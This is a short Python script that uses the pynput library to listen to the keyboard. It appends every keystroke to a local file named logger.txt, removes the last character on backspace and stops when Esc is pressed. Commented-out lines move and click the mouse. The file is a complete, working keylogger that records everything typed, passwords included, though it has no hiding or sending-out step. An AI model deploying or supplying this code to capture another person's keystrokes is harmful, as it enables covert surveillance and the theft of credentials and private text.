from pynput.keyboard import Key,Listener
# from pynput.mouse import Button, Controller
# # import pynput

def on_press(key):
    if key == Key.backspace:
        with open('logger.txt','r+') as f:
            content = f.read()
            if content:
                f.seek(0)
                f.write(content[:-1])
                f.truncate()
    else:
        with open('logger.txt','a') as l:
            try:
                l.write(key.char)
            except AttributeError:
                if key == Key.space:
                    l.write(" ")
                elif key == Key.shift or key == Key.shift_l or key == Key.shift_r:
                    l.write("")
                else:
                    l.write(f" {key} ")
            

def on_release(key):
    if key == Key.esc:
        return False
    
with Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()

# mouse = Controller()

# mouse.position = (500,500)
# print('Current Position: {0}'.format(mouse.position))

# mouse.move(100,-200)
# mouse.press(Button.left)
# mouse.release(Button.left)



